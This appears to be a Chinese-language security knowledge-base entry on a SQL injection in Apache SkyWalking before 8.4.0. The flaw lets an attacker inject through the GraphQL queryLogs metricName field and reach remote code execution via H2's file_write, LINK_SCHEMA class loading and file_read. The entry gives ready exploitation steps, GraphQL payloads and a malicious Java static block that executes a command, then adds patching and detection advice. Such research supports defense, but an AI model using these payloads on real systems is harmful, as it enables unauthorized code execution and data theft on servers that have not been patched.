---
id: web-java-component-skywalking-graphql-metricname-sqli-h2-file-write-link-schema-rce
title: SkyWalking <8.4.0 GraphQL queryLogs metricName 拼接 H2 SQL 注入：file_write 写恶意 class + LINK_SCHEMA 经 Class.forName 加载执行 static 块 RCE
type: scenario
domain: web
path: web/java/component
technique: skywalking-graphql-metricname-sqli-h2-file-write-link-schema-classload-rce
tags:
- java
- skywalking
- graphql
- sqli
- h2
- file-write
- link-schema
- class-loading
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
affected_versions: < 8.4.0（原文：Skywalking 小于 v8.4.0；复现环境 8.3.0，默认 H2 存储）
verification:
  verified_by: verifier-V941
  verified_at: '2026-11-18T01:56:08+08:00'
  notes: '已对照原文与全部 33 张图核对：GraphQL queryLogs→LogQueryService→H2LogQueryDAO metricName 拼接、buildCountStatement 包装、prepareStatement 单语句限制、h2version 报错回显 1.4.196、FILE_WRITE/LINK_SCHEMA→Class.forName(initialize=true) 加载 static 块、file_read 回显、双亲委派换类名、-target 1.6、Goby 动态字节码、PR #6246 删字段修复与 12 处改动均一致；图 26 原文明确「默认配置使用 h2 且 sa 权限启动」，图 19 显示 LINK_SCHEMA 加载后 General error 属预期。affected_versions 原文明确 Skywalking<v8.4.0，复现 8.3.0。dedup：与既有 H2 CREATE ALIAS 卡、通用 GraphQL filter 注入卡非同链，库内无其它 SkyWalking 卡，不重复。未验证点：/graphql 默认 12800 端口为常识补充，原文仅提及 UI 8081'
url: /docs/web/java/component/web-java-component-skywalking-graphql-metricname-sqli-h2-file-write-link-schema-rce/
draft: false
kb_aliases:
- Apache SkyWalking RCE
- SkyWalking GraphQL SQL 注入
- H2LogQueryDAO metricName 注入
- H2 file_write LINK_SCHEMA 类加载 RCE
- SkyWalking 8.4.0 之前 SQL 注入
---

## 一句话结论

Apache SkyWalking OAP 在 8.4.0 之前的 `H2LogQueryDAO.queryLogs` 把 GraphQL `LogQueryCondition.metricName` 直接拼接进 H2 SQL（前两次 SQL 注入 CVE-2020-9483 / CVE-2020-13921 修复不完整遗留的点），默认 H2 存储且以 `sa` 权限启动；攻击者可经 `/graphql` 的 `queryLogs` 注入单条 SELECT，用 H2 内置函数 `file_write` 把恶意 `.class` 写入服务器工作目录，再用 `LINK_SCHEMA` 的 driver 参数触发 `Class.forName` 加载该类，`static` 初始化块执行任意 Java 代码，配合 `file_read` 可回显命令结果。

## 原理

- 注入链条：GraphQL resolver `LogQuery.queryLogs(condition)` 把 `condition.getMetricName()` 传入 `LogQueryService.queryLogs` → `H2LogQueryDAO.queryLogs`，后者执行 `sql.append("from ").append(metricName).append(" where ")`，metricName 完全可控且未参数化。
- 执行形态：SQL 再经 `buildCountStatement` 包成 `select count(1) total from (select 1 + sql + )`，由 `h2Client.executeQuery` → `connection.prepareStatement(sql)` 执行。PreparedStatement 一次只能编译一条语句，因此不能用 `;CREATE ALIAS ...;CALL ...` 堆叠注入，只能在单条 SELECT 的表达式里调用 H2 函数。
- 报错回显原语：构造 `INFORMATION_SCHEMA.USERS union all select h2version())a where 1=? or 1=? or 1=? --` 使 union 列与原查询对齐，并用注释截断原 where 条件；H2 类型转换报错会把函数返回值带进 GraphQL 的 errors 消息（如带出 H2 版本 1.4.196）。
- 写文件原语 `FILE_WRITE(blobValue, fileNameString)`：H2 内置函数，把参数写入文件并返回字节数；H2 以 `sa` 管理员权限运行，可写进程工作目录。把恶意 class 文件的 hex 字符串作为 blobValue 即可落盘一个类文件。
- 类加载原语 `LINK_SCHEMA(targetSchemaString, driverString, urlString, userString, passwordString, sourceSchemaString)`：其内部 `DbConnection.getConnection` 对第二个参数 driver 执行 `loadUserClass(driver)`，最终走到 `Class.forName(className)`（initialize=true）；攻击者把第二参数设为刚写入的类名，类加载时 `static` 初始化块执行任意 Java 代码。恶意类不是 JDBC Driver，加载后会抛 `General error`/`CLASS_NOT_FOUND` 之类异常，但 static 块已执行，失败不影响 RCE。
- 回显：恶意类 `static` 块把命令输出写入 `output.txt`，再注入 `select file_read('output.txt',null)` 读出，解决不出网场景。
- 修复背景：CVE-2020-9483（`H2MetricsQueryDAO` 的 id 拼接）与 CVE-2020-13921（多个 DAO 参数拼接）修复时遗漏了 `H2LogQueryDAO` 的 metricName 等三处；本漏洞在 8.4.0 中通过直接删除 metricName 字段（PR #6246，连带修改 12 处文件）修复。
- 利用约束（原文踩坑）：同名类受双亲委派影响只能加载一次，每执行一条命令需换新类名重新 write + load；恶意类需用不高于目标 JDK 的 `-target` 编译（如 `javac -target 1.6 -source 1.6`），否则低版本 JVM 报 General error；用 IDEA 调试会改写 classpath 导致加载失败，需用官方发行版 `startup.bat` 启动。

## 触发条件

- Apache SkyWalking OAP < 8.4.0（原文复现 8.3.0），使用默认 H2 存储且 H2 以 `sa` 权限启动。
- OAP 的 GraphQL 端点（默认 12800 端口 `/graphql`，原文调试环境为 UI 8081 + OAP）可被攻击者访问且未做鉴权/过滤。
- 进程对工作目录有写权限（满足 H2 `FILE_WRITE` 与后续类加载的路径一致性）。
- 攻击者可提交 `queryLogs` 查询并控制 `metricName`；JDK 版本需不低于恶意类的编译目标版本。

## 利用步骤

1. 探测注入：提交 `condition.metricName = INFORMATION_SCHEMA.USERS union all select h2version())a where 1=? or 1=? or 1=? --`，从 GraphQL errors 中读取 H2 版本，确认注入与报错回显可用。
2. 准备恶意类：`static` 块中执行命令并把结果写入 `output.txt`，编译（低 `-target`）后取 class 文件 hex 字符串。
3. 写类文件：`condition.metricName = INFORMATION_SCHEMA.USERS union all select file_write('<class 文件 hex>','evilClass'))a where 1=? or 1=? or 1=? --`，把 class 写入服务器工作目录。
4. 触发加载：`condition.metricName = INFORMATION_SCHEMA.USERS union all select LINK_SCHEMA('T2','evilClass','jdbc:h2:./t2','sa','sa','PUBLIC'))a where 1=? or 1=? or 1=? --`，`Class.forName('evilClass')` 执行 static 块；返回 General error 属预期。
5. 回显：`condition.metricName = INFORMATION_SCHEMA.USERS union all select file_read('output.txt',null))a where 1=? or 1=? or 1=? --` 读回命令输出。
6. 执行下一条命令时换新的类名（随机后缀）重复 3–4 步，规避双亲委派。

## PoC

最小验证请求（替换 payload 即可；`metricName` 中的 `?` 为原 SQL 占位符，`--` 注释掉层叠查询的剩余部分）：

```graphql
query {
  queryLogs(condition: {
    metricName: "INFORMATION_SCHEMA.USERS union all select h2version())a where 1=? or 1=? or 1=? --"
  }) { total }
}
```

```graphql
query {
  queryLogs(condition: {
    metricName: "INFORMATION_SCHEMA.USERS union all select file_write('<hex>','evilClass'))a where 1=? or 1=? or 1=? --"
  }) { total }
}
```

恶意类 static 块最小示例（命令输出写文件供 file_read 回显）：

```java
static {
  try {
    Process p = Runtime.getRuntime().exec("whoami");
    java.util.Scanner s = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");
    java.io.FileWriter w = new java.io.FileWriter("output.txt");
    w.write(s.hasNext() ? s.next() : "");
    w.close();
  } catch (Exception e) { }
}
```

## 变体与关联

- 同源历史漏洞：CVE-2020-9483（`H2MetricsQueryDAO` 把 id 直接拼接，改预编译修复）、CVE-2020-13921（`H2AlarmQueryDAO`/`H2MetadataQueryDAO`/`H2TraceQueryDAO`/MySQL 等参数拼接）；本漏洞为 8.4.0 前遗留的 `H2LogQueryDAO.metricName`，`H2AggregationQueryDAO`/`H2TopNRecordsQueryDAO` 等当时也未修。
- 单语句 SQL 注入下的 H2 RCE 手法对比：`CREATE ALIAS` 需要堆叠/`INIT` 多语句能力；本链只用一条 SELECT，`file_write` 写 class + `LINK_SCHEMA` 走 `Class.forName` 加载，适合只能 union 表达式回显的注入点。关联 [[web-java-component-h2-create-alias-file-write-system-load]]（H2 受限环境用 `CREATE ALIAS FOR` 组合静态方法写文件并 `System.load`）。
- 工具化变体：Goby 插件按命令动态拼 class 文件 hex（随机 5 位类名后缀 + 命令 hex 替换），解决类名去重与不同 JDK 兼容问题。
- 其他可读回显的 H2 函数：`file_read(fileName, null)` 返回文件内容，也可用于任意文件读取。

## 检测与防御

- 修复：升级 Apache SkyWalking ≥ 8.4.0（删除 queryLogs 的 metricName 字段）；对 GraphQL 端点做鉴权与访问控制，禁止外网直连 OAP 12800。
- 加固：生产环境不要使用 `sa` 运行 H2，避免默认 H2 存储；限制 OAP 进程对工作目录的写权限；JDBC 查询全部参数化，禁止字符串拼接用户输入。
- 检测：GraphQL 请求的 metricName 中出现 `union all select`、`INFORMATION_SCHEMA`、`file_write`、`LINK_SCHEMA`、`file_read`、`h2version` 等关键字；OAP 工作目录出现新的 `.class` 文件；日志出现 `General error` 且 SQL 文本含 LINK_SCHEMA；`Class.forName` 加载未知类名（含随机后缀）。
